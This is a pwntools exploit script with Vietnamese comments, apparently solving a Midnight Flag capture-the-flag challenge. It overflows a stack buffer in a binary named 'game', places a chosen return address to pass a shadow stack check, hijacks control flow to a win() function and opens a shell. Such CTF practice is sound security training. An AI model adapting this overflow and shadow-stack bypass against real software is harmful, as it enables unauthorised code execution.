from pwn import *

# Thiết lập môi trường
context.binary = exe = ELF('./game')
# context.log_level = 'debug'

# p = process('./game')
p = remote('dyn-02.midnightflag.fr', 12375)

# Lấy địa chỉ tự động từ file ELF
win_addr = exe.symbols['win'] 
# Địa chỉ trả về để khớp Shadow Stack (NOP sau CALL play trong do_reset)
# Dựa trên disassembly của bạn là 0x4013b9
ret_to_reset = 0x4013b9 

log.info(f"Win address: {hex(win_addr)}")
log.info(f"Shadow stack bypass addr: {hex(ret_to_reset)}")

# --- BƯỚC 1: Lượt play() đầu tiên ---
p.sendafter(b"name:\n", b"Zennis\n")

# Đợi đến chữ 'Flee' thay vì '>' để tránh lỗi buffering
p.sendlineafter(b"Flee\n", b"4") 

# --- BƯỚC 2: do_reset() gọi play() lần thứ hai ---
p.sendafter(b"name:\n", b"Zennis_2\n")

# Chọn option 1 để trigger Stack Overflow
p.sendlineafter(b"Flee\n", b"1")

# --- BƯỚC 3: Gửi Payload ---
# Offset 56 bytes dựa trên phân tích rbp-0x30 của GCC -O0
payload = b"A" * 56 
payload += p64(ret_to_reset) # Phải đúng địa chỉ này để pass shadow_stack_pop
payload += b"B" * 8          # Ghi đè Saved RBP của do_reset
payload += p64(win_addr)     # Ghi đè Return Address của do_reset thành win()

p.sendafter(b"255):\n", payload)

# --- BƯỚC 4: Thoát để thực thi chuỗi RET ---
# Quay lại menu của play() lần 2, chọn 0 để thoát
p.sendlineafter(b"Flee\n", b"0")

# Hy vọng nhận được Shell
log.success("Exploit sent! Checking for shell...")
p.interactive()